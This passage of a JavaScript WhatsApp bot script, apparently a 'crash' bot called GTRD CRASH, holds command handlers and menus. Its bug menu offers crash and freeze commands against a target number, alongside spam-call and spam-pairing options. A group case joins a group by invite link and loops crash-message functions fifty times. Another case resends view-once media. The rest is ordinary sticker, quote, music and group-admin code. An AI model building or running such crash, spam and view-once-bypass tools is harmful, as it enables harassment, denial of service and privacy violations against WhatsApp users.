    },
    viewOnce: true
  };

  return sock.sendMessage(m.chat, buttonMessage, { quoted: lol });
}
const kontolreply = (teks) => {
    return sock.sendMessage(m.chat, {
        text: teks,
        contextInfo: {
            externalAdReply: {
                showAdAttribution: true,
                title: `⏤͟͟͞͞☆ 𝗫𝗜𝗢𝗡 「 DIMZ 」l   🐉`,
                body: `⏤͟͟͞͞◉⃤⃝⃟𝗚𝗧𝗥𝗗 𝗖𝗥𝗔𝗦𝗛 👹☠️`,
                mediaType: 3,
                renderLargerThumbnail: false,
                thumbnailUrl: RandomMenu,
                sourceUrl: `https://whatsapp.com/channel/0029VbAoNus7dmebOOw5Ef30`
            }
        }
    }, { quoted: lol });
}

const lol = {
  key: {
    fromMe: false,
    participant: "0@s.whatsapp.net",
    remoteJid: "status@broadcast"
  },
  message: {
    orderMessage: {
      orderId: "2009",
      thumbnail: babi,
      itemCount: "9999",
      status: "INQUIRY",
      surface: "",
      message: `𝐆𝐨𝐝|marc\n𝐂𝐨𝐦𝐦𝐚𝐝 : ${command}`,
      token: "AR6xBKbXZn0Xwmu76Ksyd7rnxI+Rx87HfinVlW4lwXa6JA=="
    }
  },
  contextInfo: {
    mentionedJid: ["120363419120441542@s.whatsapp.net"],
    forwardingScore: 999,
    isForwarded: true,
  }
}

const lol2 = {
  key: {
    fromMe: false,
    participant: "0@s.whatsapp.net",
    remoteJid: "status@broadcast"
  },
  message: {
    orderMessage: {
      orderId: "2009",
      thumbnail: babi,
      itemCount: "9741",
      status: "INQUIRY",
      surface: "CATALOG",
      message: `Sender : @${m.sender.split('@')[0]}\nCommand : ${command}`,
      token: "AR6xBKbXZn0Xwmu76Ksyd7rnxI+Rx87HfinVlW4lwXa6JA=="
    }
  },
  contextInfo: {
    mentionedJid: ["120363369514105242@s.whatsapp.net"],
    forwardingScore: 999,
    isForwarded: true,
  }
}
		
const ThumbUrl = "https://j.top4top.io/p_3319xbxss1.jpeg"
function getRandomFile(ext) {
    return `${Math.floor(Math.random() * 10000)}${ext}`;
}
async function makeStickerFromUrl(imageUrl, sock, m) {
    try {
        let buffer;
        if (imageUrl.startsWith("data:")) {
            const base64Data = imageUrl.split(",")[1];
            buffer = Buffer.from(base64Data, 'base64');
        } else {
            const response = await axios.get(imageUrl, { responseType: 'arraybuffer' });
            buffer = Buffer.from(response.data, "binary");
        }
        
        const webpBuffer = await sharp(buffer)
            .resize(512, 512, { fit: 'contain', background: { r: 255, g: 255, b: 255, alpha: 0 } })
            .webp({ quality: 70 })
            .toBuffer();
        
        const penis = await addExif(webpBuffer, global.packname, global.author)

        const fileName = getRandomFile(".webp");
        fs.writeFileSync(fileName, webpBuffer);

        await sock.sendMessage(m.chat, {
            sticker: penis,
            contextInfo: {
                externalAdReply: {
                    showAdAttribution: true,
                    title: `⏤͟͟͞͞☆ 𝗫𝗜𝗢𝗡 「 DIMZ 」`,
                    body: `⏤͟͟͞͞◉⃤⃝⃟𝗚𝗧𝗥𝗗 𝗖𝗥𝗔𝗦𝗛 👹☠️`,
                    mediaType: 3,
                    renderLargerThumbnail: false,
                    thumbnailUrl: ThumbUrl, 
                    sourceUrl: `https://youtube.com/@fazzofficial`
                }
            }
        }, { quoted: m });

        fs.unlinkSync(fileName);
    } catch (error) {
        console.error("Error creating sticker:", error);
        xreplyWithButton('Terjadi kesalahan saat membuat stiker. Coba lagi nanti.');
    }
}

let resize = async (image, width, height) => {
    let oyy = await jimp.read(image)
    let kiyomasa = await oyy.resize(width, height).getBufferAsync(jimp.MIME_JPEG)
    return kiyomasa
}

let limitUser = PremOnly ? 1 : global.limitCount
async function useLimit(sender, amount) {
     users.limit -= amount;
     users.totalLimit += amount;
     m.reply(`Limit Anda Telah Digunakan Sebanyak ${amount} Dari ${users.limit} Limit Kamu`,
        );
 }
  
//=================================================//

const RunTime = `_${runtime(process.uptime())}_`
const namaOrang = m.pushName || "No Name";
const info = `${namaOrang}`;
const pickRandom = (arr) => {
return arr[Math.floor(Math.random() * arr.length)]
}
switch(command) {
case 'menu': {
  let limitnya = useLimit;
  let Menu = `*— ( 🕊 ) 禿 Halo... ${info}*
*Gunakan Lah Script Dengan Bijak, Not Jual My Script Free 😼*

*な Information  Script*
*参 Developer Script :* ⏤͟͟͞͞☆ XION「 DIMZ 」
*左 Name Script :* ~⏤͟͟͞͞◉⃤⃝⃟𝗚𝗧𝗥𝗗 𝗖𝗥𝗔𝗦𝗛~ 👹☠️ 
*⺓ Verison Script :* 1.0 Free Only!  
*グ Bot Mode* ${sock.public ? "Public 開" : "Private 用"}
\`ボ\` *Status User:* ${DevOnly ? "Owner 公" : PremOnly ? "Premium プム" : "User"}
\`見 Runtime : ${runtime(process.uptime())}\``;
const buttons = [
  {
    buttonId: '.owner',
    buttonText: {
      displayText: '𝐃𝐞𝐯𝐨𝐥𝐨𝐩𝐞𝐫'
    }
  },
  {
    buttonId: '.buysc',
    buttonText: {
      displayText: '𝐁𝐮𝐲 𝐒𝐜𝐫𝐢𝐩𝐭'
    }
  }
];

const buttonMessage = {
  image: { url: RandomMenu },
  caption: Menu,
  footer: '⏤͟͟͞͞☆ 𝗫𝗜𝗢𝗡 「 DIMZ 」 ',
  buttons: buttons,
  headerType: 6,
  contextInfo: { 
    forwardingScore: 99999,
    isForwarded: true,
    forwardedNewsletterMessageInfo: {
      newsletterJid: "120363419434710902@newsletter", // id saluran
      serverMessageId: null,
      newsletterName: `𝐈𝐍𝐅𝐎𝐑𝐌𝐀𝐓𝐈𝐎𝐍 || 𝗚𝗧𝗥𝗗 𝗖𝗥𝗔𝗦𝗛 - ( 🕊 ) -`
    },
    mentionedJid: ['13135550002@s.whatsapp.net'],
  },
  viewOnce: true
};

const nativeFlowButton = {
  buttonId: 'action',
  buttonText: { displayText: 'Options' },
  type: 4,
  nativeFlowInfo: {
    name: 'single_select',
    paramsJson: JSON.stringify({
      title: "𝗠𝗘𝗡𝗨 𝗦𝗖𝗥𝗜𝗣𝗧",
      sections: [
        {
          title: "⌜ 𝗕𝗨𝗚 𝗫 𝗢𝗪𝗡𝗘𝗥 ⌟",
          highlight_label: "〽️",
          rows: [
            {
              header: "",
              title: "𝐁𝐔𝐆 - 𝐌𝐄𝐍𝐔",
              description: "",
              id: `.bugmenu`
            },
            {
              header: "",
              title: "𝐎𝐖𝐍𝐄𝐑 - 𝐌𝐄𝐍𝐔",
              description: "",
              id: `.ownmenu`
            }
          ]
        },
        {
          title: "⌜ 𝐂𝐫𝐞𝐝𝐳 Ϟ 𝐇𝐚𝐥𝐥 ⌟",
          highlight_label: "",
          rows: [
            {
              header: "",
              title: "𝐓𝐡𝐚𝐧𝐤𝐬 𝐓𝐨𝐨",
              description: "",
              id: `.tqto`
            }
          ]
        },
        {
          title: "⏤͟͟͞͞◉⃤⃝⃟𝗚𝗧𝗥𝗗 𝗖𝗥𝗔𝗦𝗛 👹☠️",
          highlight_label: "🌹",
          rows: [
            {
              header: "",
              title: "𝐎𝐰𝐧𝐞𝐫",
              description: "",
              id: `.owner`
            },
            {
              header: "",
              title: "𝐁𝐮𝐲 𝐒𝐜𝐫𝐢𝐩𝐭",
              description: "",
              id: `.buysc`              
            }
          ]
        }
      ]
    })
  },
  viewOnce: true
};

buttonMessage.buttons.push(nativeFlowButton);

return await sock.sendMessage(m.chat, buttonMessage, { quoted: lol });
}
break
// bug menu
case 'bugmenu': {
let limitnya = useLimit
let Menu = `*— ( な ) 🐣 Olaa.. ${info}*
\`\`\`Selamat Datang Di Menu Kami Ya Ayam  \`\`\`

╭━≫ 血 BUG - MENU ࿐ 
┃ ▸ ..dimz-invis
┃ ▸ ..dimz-invis2
┃ ▸ ..dimz-force
┃ ▸ ..dimz-crash
┃ ▸ ..dimz-blank
┃ ▸ ..dimz-dozer
┃ ▸ ..protox-dimz
┃ ▸ ..xandros-ui
┃ ▸ ..xdelayui
┃ ▸ ..uiforce
┃ ▸ ..xios
┃ ▸ ..trashios
╰━━━━━━━━━━━〣

╭━≫ 血 BUG - SPAM ࿐
┃ ▸ ..spammenu
┃ ▸ ..spamcall
┃ ▸ ..spampair
╰━━━━━━━━━━━〣

╭━≫ 血 BUG - GROUP ࿐
┃ ▸ ..stuckgb
┃ ▸ ..crashgb
┃ ▸ ..blankgb
╰━━━━━━━━━━━〣
\`クラッシャーフォーエックス\`
Press The Menu Button Below 🩸`
const buttons = [
  {
    buttonId: '.owner',
    buttonText: {
      displayText: '༑⌁𝐃𝐞͢𝐯𝐨𝐥𝒐ͯ͢𝒑𝒆𝒓ཀ͜͡'
    }
  },
  {
    buttonId: '.buysc',
    buttonText: {
      displayText: '༑⌁𝐁𝐮͢𝐲 𝑺͢𝒄𝒓𝒊ͯ͢𝒑𝒕ཀ͜͡'
    }
  }
];

const buttonMessage = {
  image: { url: RandomMenu },
  caption: Menu,
  footer: '⏤͟͟͞͞☆ 𝗫𝗜𝗢𝗡 「 DIMZ 」',
  buttons: buttons,
  headerType: 6,
  contextInfo: { 
    forwardingScore: 99999,
    isForwarded: true,
    forwardedNewsletterMessageInfo: {
      newsletterJid: "120363419434710902@newsletter", // GANTI ID 2
      serverMessageId: null,
      newsletterName: `𝐈𝐍𝐅𝐎𝐑𝐌𝐀𝐓𝐈𝐎𝐍 || 𝗚𝗧𝗥𝗗 𝗖𝗥𝗔𝗦𝗛 - ( 🕊 ) -`
    },
    mentionedJid: ['13135550002@s.whatsapp.net'],
  },
  viewOnce: true
};

const nativeFlowButton = {
  buttonId: 'action',
  buttonText: { displayText: 'Options' },
  type: 4,
  nativeFlowInfo: {
    name: 'single_select',
    paramsJson: JSON.stringify({
      title: "𝐌𝐄𝐍𝐔 𝐒𝐂𝐑𝐈𝐏𝐓", // 𝐊𝐨𝐧
      sections: [
        {
          title: "⌜ 𝗕𝗨𝗚 𝗫 𝗢𝗪𝗡𝗘𝗥 ⌟",
          highlight_label: "〽️",
          rows: [
            {
              header: "",
              title: "𝐁𝐔𝐆 𝐌𝐄𝐍𝐔",
              description: "",
              id: `.bugmenu`
            },
            {
              header: "",
              title: "𝐎𝐖𝐍𝐄𝐑 𝐌𝐄𝐍𝐔",
              description: "",
              id: `.ownmenu`
            }
          ]
        },
        {
          title: "⌜ 𝐂𝐫𝐞𝐝𝐳 Ϟ 𝐇𝐚𝐥𝐥 ⌟",
          highlight_label: "",
          rows: [
            {
              header: "",
              title: "𝐓𝐡𝐚𝐧𝐤𝐬 𝐓𝐨𝐨",
              description: "",
              id: `.tqto`
            }
          ]
        },
        {
          title: "⏤͟͟͞͞◉⃤⃝⃟𝗚𝗧𝗥𝗗 𝗖𝗥𝗔𝗦𝗛 👹☠️",
          highlight_label: "🌹",
          rows: [
            {
              header: "",
              title: "𝐎𝐰𝐧𝐞𝐫",
              description: "",
              id: `.owner`
            },
            {
              header: "",
              title: "𝐁𝐮𝐲 𝐒𝐜𝐫𝐢𝐩𝐭",
              description: "",
              id: `.buysc`              
            }
          ]
        }
      ]
    })
  },
  viewOnce: true
};

buttonMessage.buttons.push(nativeFlowButton);

return await sock.sendMessage(m.chat, buttonMessage, { quoted: lol });
}

break
case 'ownmenu': {
let limitnya = useLimit
let Menu = `*— ( 🕊 ) 禿 Olaa.. ${info}*
\`\`\`Selamat Datang Di Menu Kami Ya Ayam  \`\`\`

\`—( Informatipn Script )—\`
\`⺙\` *Name Script :* ⏤͟͟͞͞◉⃤⃝⃟𝗚𝗧𝗥𝗗 𝗖𝗥𝗔𝗦𝗛 👹☠️
\`⺓\` *Developer : ⏤͟͟͞͞☆ 𝗫𝗜𝗢𝗡 「 DIMZ 」* 
\`⺓\` *Botname :* ⏤͟͟͞͞◉⃤⃝⃟𝗚𝗧𝗥𝗗 𝗖𝗥𝗔𝗦𝗛 👹☠️
\`⺓\` *Verison :* 1.0 Free Only! 
\`グ\` *Mode* : ${sock.public ? "Public 開" : "Self 用"}
\`ボ\` *Status* : ${DevOnly ? "Owner 公" : PremOnly ? "Premium プム" : "User"}
\`見 Runtime : ${runtime(process.uptime())}\`

「 \`𝗦𝗘𝗧𝗜𝗜𝗡𝗚 𝗕𝗢𝗧\` 」
│ *sᴇʟғ*
│ *ᴘᴜʙʟɪᴄ*
 
│ ᴀᴅᴅᴘʀᴇᴍ *‹62xxx›*
│ ᴅᴇʟᴘʀᴇᴍ *‹62xxx›*
│ ᴀᴅᴅᴏᴡɴᴇʀ *‹62xxx›*
│ ᴅᴇʟᴏᴡɴᴇʀ *‹62xxx›*
 
│ sᴇᴛᴘᴘ *‹62xxx›*
│ ᴅᴇʟᴘᴘ *‹62xxx›*


「 \`𝗚𝗥𝗢𝗨𝗣 𝗠𝗘𝗡𝗨\` 」
│ ᴋɪᴄᴋ *‹62xxx›*
│ ᴛᴀɢᴀʟʟ *‹TagMember›*
│ ʟɪɴᴋɢʀᴏᴜᴘ *‹InGroup›*
│ ʀᴇsᴇᴛʟɪɴᴋɢᴄ *‹InGroup›*
│ ᴊᴏɪɴ *‹LinkGroup›*

「 \`𝗧𝗢𝗢𝗟𝗦 𝗠𝗘𝗡𝗨\` 」
│ ᴛᴇᴍᴘʙᴀɴ *‹62xxx›*
│ ʀᴇᴀᴄᴛᴄʜ *‹LinChannel›*
│ ᴛᴏᴜʀʟ *‹Reply/Image›*
│ ʙʀᴀᴛ *‹Text›*
│ ʀᴠᴏ *‹Video/Image›*

「 \`𝗙𝗨𝗡𝗡 𝗠𝗘𝗡𝗨\` 」
│ ᴛɪᴋᴛᴏᴋ *‹Reply/Link›*
│ ᴘʟᴀʏ *‹SearchMusic›*
│ ᴛᴏᴠɴ *‹Reply/Image›*
│ sᴛɪᴄᴋᴇʀ *‹Reply/Image›*
│ ǫᴄ *‹Text›*`
const buttons = [
  {
    buttonId: '.owner',
    buttonText: {
      displayText: '༑⌁⃰𝐃𝐞͢𝐯𝐨𝐥𝒐ͯ͢𝒑𝒆𝒓ཀ͜͡'
    }
  },
  {
    buttonId: '.buysc',
    buttonText: {
      displayText: '༑𝐁𝐮͢𝐲 𝑺͢𝒄𝒓𝒊ͯ͢𝒑𝒕ཀ͜͡'
    }
  }
];

const buttonMessage = {
  image: { url: RandomMenu },
  caption: Menu,
  footer: '⏤͟͟͞͞☆ 𝗫𝗜𝗢𝗡 「 DIMZ 」',
  buttons: buttons,
  headerType: 6,
  contextInfo: { 
    forwardingScore: 99999,
    isForwarded: true,
    forwardedNewsletterMessageInfo: {
      newsletterJid: "120363419434710902@newsletter", // Ganti Id 3
      serverMessageId: null,
      newsletterName: `𝐈𝐍𝐅𝐎𝐑𝐌𝐀𝐓𝐈𝐎𝐍 || 𝗚𝗧𝗥𝗗 𝗖𝗥𝗔𝗦𝗛 - ( 🕊 ) -`
    },
    mentionedJid: ['13135550002@s.whatsapp.net'],
  },
  viewOnce: true
};

const nativeFlowButton = {
  buttonId: 'action',
  buttonText: { displayText: 'Options' },
  type: 4,
  nativeFlowInfo: {
    name: 'single_select',
    paramsJson: JSON.stringify({
      title: "𝐌𝐄𝐍𝐔 𝐒𝐂𝐑𝐈𝐏𝐓",
      sections: [
        {
          title: "⌜ 𝗕𝗨𝗚 𝗫 𝗢𝗪𝗡𝗘𝗥 ⌟",
          highlight_label: "〽️",
          rows: [
            {
              header: "",
              title: "𝐁𝐔𝐆 𝐌𝐄𝐍𝐔",
              description: "",
              id: `.bugmenu`
            },
            {
              header: "",
              title: "𝐎𝐖𝐍𝐄𝐑 𝐌𝐄𝐍𝐔",
              description: "",
              id: `.ownmenu`
            }
          ]
        },
        {
          title: "⌜ 𝐂𝐫𝐞𝐝𝐳 Ϟ 𝐇𝐚𝐥𝐥 ⌟",
          highlight_label: "",
          rows: [
            {
              header: "",
              title: "𝐓𝐡𝐚𝐧𝐤𝐬 𝐓𝐨𝐨",
              description: "",
              id: `.tqto`
            }
          ]
        },
        {
          title: "⏤͟͟͞͞⃤⃝👹 𝗚𝗧𝗥𝗗 𝗖𝗥𝗔𝗦𝗛 ☠️",
          highlight_label: "🌹",
          rows: [
            {
              header: "",
              title: "⏤͟͟͞͞☆ 𝗫𝗜𝗢𝗡 「 DIMZ 」",
              description: "",
              id: `.owner`
            },
            {
              header: "",
              title: "⏤͟͟͞͞☆ 𝗫𝗜𝗢𝗡 「 DIMZ 」",
              description: "",
              id: `.buysc`              
            }
          ]
        }
      ]
    })
  },
  viewOnce: true
};

buttonMessage.buttons.push(nativeFlowButton);

return await sock.sendMessage(m.chat, buttonMessage, { quoted: lol });
}
		break

case 'xbug':
case 'type-bug': {
if (!PremOnly && !DevOnly) return xreplyWithButton("*You are not a Premium User*");
if (!q) return kontolreply(example("628xxx or tag @user"))

let mentionedJid;
if (m.mentionedJid?.length > 0) {
    mentionedJid = m.mentionedJid[0]; // ambil yang pertama ditag
} else {
    let jidx = q.replace(/[^0-9]/g, "");
    if (jidx.startsWith('0')) return kontolreply(example("62xxx"))
    mentionedJid = `${jidx}@s.whatsapp.net`;
}

let target = mentionedJid;
    
const buttons = [
  {
    buttonId: '.owner',
    buttonText: {
      displayText: ' .⃰𝐃𝐞͢𝐯𝐨𝐥𝒐ͯ͢𝒑𝒆𝒓ཀ͜͡'
    }
  },
  {
    buttonId: '.buysc',
    buttonText: {
      displayText: '༑⌁⃰𝐁𝐮͢𝐲 𝑺͢𝒄𝒓𝒊ͯ͢𝒑𝒕ཀ͜͡'
    }
  }
];

const buttonMessage = {
  image: { url: RandomBugs },
  caption: `*— ( 🐉 ) ⾷ Olaa.. ${info}*
\`\`\`Selamat Datang Di Menu Kami Ya Developer :  GTRD CRADH   \`\`\`

\`クラッシャーフォーエックス\`
*-# Attack : ${target}*
*Sellect This Type Bugs 💯*`,
  footer: 'GTRD CRADH ',
  buttons: buttons,
  headerType: 6,
  contextInfo: { 
    forwardingScore: 99999,
    isForwarded: true,
    forwardedNewsletterMessageInfo: {
      newsletterJid: "120363419434710902@newsletter", // ganti id 3
      serverMessageId: null,
      newsletterName: `𝐈𝐍𝐅𝐎𝐑𝐌𝐀𝐓𝐈𝐎𝐍 || 𝗚𝗧𝗥𝗗 𝗖𝗥𝗔𝗦𝗛 - ( 🕊 ) -`
    },
    mentionedJid: ['13135550002@s.whatsapp.net'],
  },
  viewOnce: true
};

const nativeFlowButton = {
  buttonId: 'action',
  buttonText: { displayText: 'Options' },
  type: 4,
  nativeFlowInfo: {
    name: 'single_select',
    paramsJson: JSON.stringify({
      title: "Sellect Type-Bugs",
      sections: [
        {
          title: "⏤͟͟͞͞☆ 𝗫𝗜𝗢𝗡 「 DIMZ 」",
          highlight_label: "〽️",
          rows: [
            {
              header: "",
              title: "dimz-invis",
              description: "",
              id: `.dimz-invis ${target}`
            },
            {
              header: "",
              title: "dimz-force",
              description: "",
              id: `.dimz-force ${target}`
            },
            {
              header: "",
              title: "dimz-invis",
              description: "",
              id: `.dimz-invis2 ${target}`
            },
            {
              header: "",
              title: "dimz-blank",
              description: "",
              id: `.dimz-blank ${target}` 
            },
            {
              header: "",
              title: "dimz-crash",
              description: "",
              id: `.dimz-crash ${target}`   
            },
            {
              header: "",
              title: "dimz-dozer",
              description: "",
              id: `.dimz-dozer ${target}`                                      
            }
          ]
        }
      ]
    })
  },
  viewOnce: true
};

buttonMessage.buttons.push(nativeFlowButton);

return await sock.sendMessage(m.chat, buttonMessage, { quoted: lol });
}

		break
		
case 'spammenu': {
if (!PremOnly && !DevOnly) return xreplyWithButton("*You are not a Premium User*");
if (!q) return kontolreply(example("628xxx or tag @user"))

let mentionedJid;
if (m.mentionedJid?.length > 0) {
    mentionedJid = m.mentionedJid[0]; // ambil yang pertama ditag
} else {
    let jidx = q.replace(/[^0-9]/g, "");
    if (jidx.startsWith('0')) return kontolreply(example("62xxx"))
    mentionedJid = `${jidx}@s.whatsapp.net`;
}

let target = mentionedJid;
    
const buttons = [
  {
    buttonId: '.owner',
    buttonText: {
      displayText: '༑⌁𝐃𝐞͢𝐯𝐨𝐥𝒐ͯ͢𝒑𝒆𝒓ཀ͜͡'
    }
  },
  {
    buttonId: '.buysc',
    buttonText: {
      displayText: '༑⌁⃰𝐁𝐮͢𝐲 𝑺͢𝒄𝒓𝒊ͯ͢𝒑𝒕ཀ͜͡'
    }
  }
];

const buttonMessage = {
  image: { url: RandomBugs },
  caption: `*— ( 🐉 ) ⾷ Olaa.. ${info}*
\`\`\`Selamat Datang Di Menu Kami Ya Developer : GTRD CRASH  \`\`\`

\`クラッシャーフォーエックス\`
*-# Attack : ${target}*
*Sellect This Type spam 💯*`,
  footer: 'GTRD CRASH ',
  buttons: buttons,
  headerType: 6,
  contextInfo: { 
    forwardingScore: 99999,
    isForwarded: true,
    forwardedNewsletterMessageInfo: {
      newsletterJid: "120363419434710902@newsletter", // GANTI ID
      serverMessageId: null,
      newsletterName: `𝐈𝐍𝐅𝐎𝐑𝐌𝐀𝐓𝐈𝐎𝐍 || 𝗚𝗧𝗥𝗗 𝗖𝗥𝗔𝗦𝗛 - ( 🕊 ) -`
    },
    mentionedJid: ['13135550002@s.whatsapp.net'],
  },
  viewOnce: true
};

const nativeFlowButton = {
  buttonId: 'action',
  buttonText: { displayText: 'Options' },
  type: 4,
  nativeFlowInfo: {
    name: 'single_select',
    paramsJson: JSON.stringify({
      title: "Sellect Type-Bugs",
      sections: [
        {
          title: "⏤͟͟͞͞☆ 𝗫𝗜𝗢𝗡 「 DIMZ 」",
          highlight_label: "〽️",
          rows: [
            {                        
              header: "",
              title: "𝐒𝐩𝐚𝐦𝐏𝐚𝐢𝐫",
              description: "",
              id: `.spam-pair ${target}|1000`
            },
            {
              header: "",
              title: "𝐒𝐩𝐚𝐦𝐂𝐚𝐥𝐥",
              description: "",
              id: `.spamcall ${target}`
            }
          ]
        }
      ]
    })
  },
  viewOnce: true
};

buttonMessage.buttons.push(nativeFlowButton);

return await sock.sendMessage(m.chat, buttonMessage, { quoted: lol });
}

break;
//CASR BUG GB
case 'crashgb':
case 'blankgb':
case 'forclosegb':
case 'stuckgb': {
  if (!DevOnly && !PremOnly) return xreplyWithButton(mess.owner);
  if (!q) return kontolreply(example("https://chat.whatsapp.com/"));

  try {
    await sleep(1000);
    xreplybugbutton(`Bot successfully sends a virus message`);

    let result = args[0].split("https://chat.whatsapp.com/")[1];
    let target = await sock.groupAcceptInvite(result);

    for (let i = 0; i < 50; i++) {
      await Dimzbuggb(target);
      await Dimzbuggb(target);
      await Dimzggb(target);
      await Dimzzbuggb(target);
    }
  } catch (err) {
    console.error(err);
    kontolreply("Failed to send virus. Make sure the number or link is valid.");
  }
}
// Helper function to get the phone number
async function getPhoneNumber() {
  if (m.mentionedJid?.length > 0) {
    return m.mentionedJid[0];
  } else {
    let raw = qtext.split("|")[0].replace(/[^0-9]/g, '');
    if (raw.startsWith("0")) return kontolreply(`Gunakan format internasional: 628xxx`);
    return `${raw}@s.whatsapp.net`;
  }
}

// Add Owner / Premium Handler
async function addOwnerOrPremium(commandType) {
  if (!DevOnly) return xreplyWithButton(mess.owner);

  let numero = await getPhoneNumber();
  let isValid = await sock.onWhatsApp(numero);
  if (isValid.length === 0) return kontolreply(example("628xxx or tag @user"))

  if (commandType === 'addowner' || commandType === 'addown') {
    if (!owner.includes(numero)) owner.push(numero);
    if (!Premium.includes(numero)) Premium.push(numero);
    fs.writeFileSync('./account/Own.json', JSON.stringify(owner, null, 2));
    fs.writeFileSync('./account/Prem.json', JSON.stringify(Premium, null, 2));
    xreplyWithButton(`Number ${numero.split('@')[0]} berhasil ditambahkan sebagai Owner & Premium!`);
  } else if (commandType === 'addpremium' || commandType === 'addprem') {
    if (!Premium.includes(numero)) Premium.push(numero);
    fs.writeFileSync('./account/Prem.json', JSON.stringify(Premium, null, 2));
    xreplyWithButton(`Number ${numero.split('@')[0]} berhasil ditambahkan ke Premium!`);
  }
}

// Delete Owner / Premium Handler
async function deleteOwnerOrPremium(commandType) {
  if (!DevOnly) return xreplyWithButton(mess.owner);

  let numero = await getPhoneNumber();
  let indexOwner = owner.indexOf(numero);
  let indexPremium = Premium.indexOf(numero);

  if (indexOwner === -1 && indexPremium === -1) {
    return kontolreply(`Nomor ${numero.split('@')[0]} tidak ditemukan dalam database.`);
  }

  if (commandType === 'delowner' || commandType === 'delown') {
    if (indexOwner !== -1) owner.splice(indexOwner, 1);
    if (indexPremium !== -1) Premium.splice(indexPremium, 1);
    fs.writeFileSync('./account/Own.json', JSON.stringify(owner, null, 2));
    fs.writeFileSync('./account/Prem.json', JSON.stringify(Premium, null, 2));
    xreplyWithButton(`Number ${numero.split('@')[0]} berhasil dihapus dari database!`);
  } else if (commandType === 'delpremium' || commandType === 'delprem') {
    if (indexPremium !== -1) {
      Premium.splice(indexPremium, 1);
      fs.writeFileSync('./account/Prem.json', JSON.stringify(Premium, null, 2));
      xreplyWithButton(`Number ${numero.split('@')[0]} berhasil dihapus dari Premium!`);
    } else {
      kontolreply(`Nomor ${numero.split('@')[0]} tidak ada dalam database Premium.`);
    }
  }
}

break
  case 'addowner':
  case 'addown':
    await addOwnerOrPremium('addowner');
    break;

  case 'delowner':
  case 'delown':
    await deleteOwnerOrPremium('delowner');
    break;

  case 'addpremium':
  case 'addprem':
    await addOwnerOrPremium('addpremium');
    break;

  case 'delpremium':
  case 'delprem':
    await deleteOwnerOrPremium('delpremium');
  break;
  
case 'qc': {
  if (!q) return kontolreply(`Send command with text. ${prefix + command} Hai`);
  let obj = {
    type: 'quote',
    format: 'png',
    backgroundColor: '#ffffff',
    width: 512,
    height: 768,
    scale: 2,
    messages: [
      {
        entities: [],
        avatar: true,
        from: {
          id: 1,
          name: `${pushname}`,
          photo: { 
            url: await sock.profilePictureUrl(m.sender, "image").catch(() => 'https://cdn.pixabay.com/photo/2015/10/05/22/37/blank-profile-picture-973460_960_720.png?q=60'),
          }
        },
        text: `${q}`,
        replyMessage: {},
      },
    ],
  };
  let response = await axios.post('https://bot.lyo.su/quote/generate', obj, {
    headers: {
      'Content-Type': 'application/json',
    },
  });
  let buffer = Buffer.from(response.data.result.image, 'base64');
  sock.sendImageAsSticker(m.chat, buffer, m, { packname: `${global.packname}`, author: `${global.author}` });
}
break;
case "play": {
        if (!qtext) return kontolreply(`send title song\n example ${prefix + command} ransom`);
        let search = await yts(qtext);
        let telaso = search.all[0].url;
        let puqi = await VocalRemover(telaso);
          let vocalAudio = puqi.stuffs.find(item => item.bizType === 'origin').key;
          sock.sendMessage(m.chat, {
              audio: { url : vocalAudio },
              mimetype: 'audio/mpeg', 
              ptt: true
          },{ quoted:m })
        }
      break
case "rvo":
case "readvo":
case 'readviewonce':
case 'readviewoncemessage': {

  if (!m.quoted) return kontolreply("Reply to an image/video that you want to view");
  if (m.quoted.mtype !== "viewOnceMessageV2" && m.quoted.mtype !== "viewOnceMessage") 
    return kontolreply("This is not a view-once message.");

  let msg = m.quoted.message;
  let type = Object.keys(msg)[0];

  if (!["imageMessage", "videoMessage"].includes(type)) {
    return kontolreply("The quoted message is not an image or video.");
  }

  // Download media content
  let media = await downloadContentFromMessage(msg[type], type === "imageMessage" ? "image" : "video");

  let bufferArray = [];
  for await (const chunk of media) {
    bufferArray.push(chunk);
  }
  let buffer = Buffer.concat(bufferArray);

  // Send media according to type (image or video)
  if (type === "videoMessage") {
    await sock.sendMessage(m.chat, { video: buffer, caption: msg[type].caption || "" });
  } else if (type === "imageMessage") {
    await sock.sendMessage(m.chat, { image: buffer, caption: msg[type].caption || "" });
  }
  await sock.sendMessage(m.chat, { react: { text: '✅', key: m.key } }); 
}
break
case "setpp": {
  if (!DevOnly) return 
  if (!m.quoted) return kontolreply("Reply to an image with this command to set profile picture!");
  
  try {
    const media = await sock.downloadAndSaveMediaMessage(m.quoted);
    const { img } = await generateProfilePicture(media);

    await sock.query({
      tag: "iq",
      attrs: {
        to: BotNum,
        type: "set",
        xmlns: "w:profile:picture"
      },
      content: [{
        tag: "picture",
        attrs: {
          type: "image"
        },
        content: img
      }]
    });

    await xreplyWithButton("Profile picture set successfully!");
  } catch (error) {
    console.error(error);
    await xreplyWithButton("Failed to set profile picture. Make sure you replied to an image and try again.");
  }
}
break
case "delpp": {
if (!DevOnly) return 
  sock.removeProfilePicture(sock.user.id);
  xreplyWithButton("Success Delete Profile Picture");
}
break;
case 'tovn': {
  if (!/video/.test(mime) && !/audio/.test(mime)) return kontolreply(`Reply media with caption ${prefix + command}`);
  if (!quoted) return kontolreply(`Reply video/vn with caption ${prefix + command}`);
  
  let media = await quoted.download();
  let { toAudio } = require('./database/pusat/Data4');
  let audio = await toAudio(media, 'mp4');
  
  sock.sendMessage(m.chat, { audio, mimetype: 'audio/mpeg', ptt: true }, { quoted: m });
}
break;
case 'tagall': {
  if (!DevOnly) return 
  if (!m.isGroup) return 
  sock.sendMessage(from, { text: q ? q : 'Apocalypse Always Stay In Here', mentions: participants.map(a => a.id) }, { quoted: m });
}
break;
case 'kick': {
if (!DevOnly) return 
  if (!m.isGroup) return 
  if (!BotAdm) return  
  if (!Adm) return 

  let users = m.mentionedJid[0] ? m.mentionedJid[0] : m.quoted ? m.quoted.sender : qtext.replace(/[^0-9]/g, '') + '@s.whatsapp.net';
  if (!q) return kontolreply("Send number / tag users ");
  await sock.groupParticipantsUpdate(from, [users], 'remove');
}
break;
case 'linkgroup': case 'linkgc': {
  if (!DevOnly) return 
  if (!m.isGroup) return 
  if (!BotAdm) return  

  let responsegg = await sock.groupInviteCode(from);
  sock.sendText(from, `https://chat.whatsapp.com/${responsegg}\n\nLink Group : ${groupMetadata.subject}`, m, { detectLink: true });
}
break;
case 'resetlinkgc': {
  if (!DevOnly) return 
  if (!m.isGroup) return 
  if (!BotAdm) return  
  
  sock.groupRevokeInvite(from);
}
break;
case 'public': {
  if (!DevOnly) return 
  sock.public = true;
  xreplyWithButton(`*Success Change Mode Self To Public*`);
}
break;
case 'self': case 'private': {
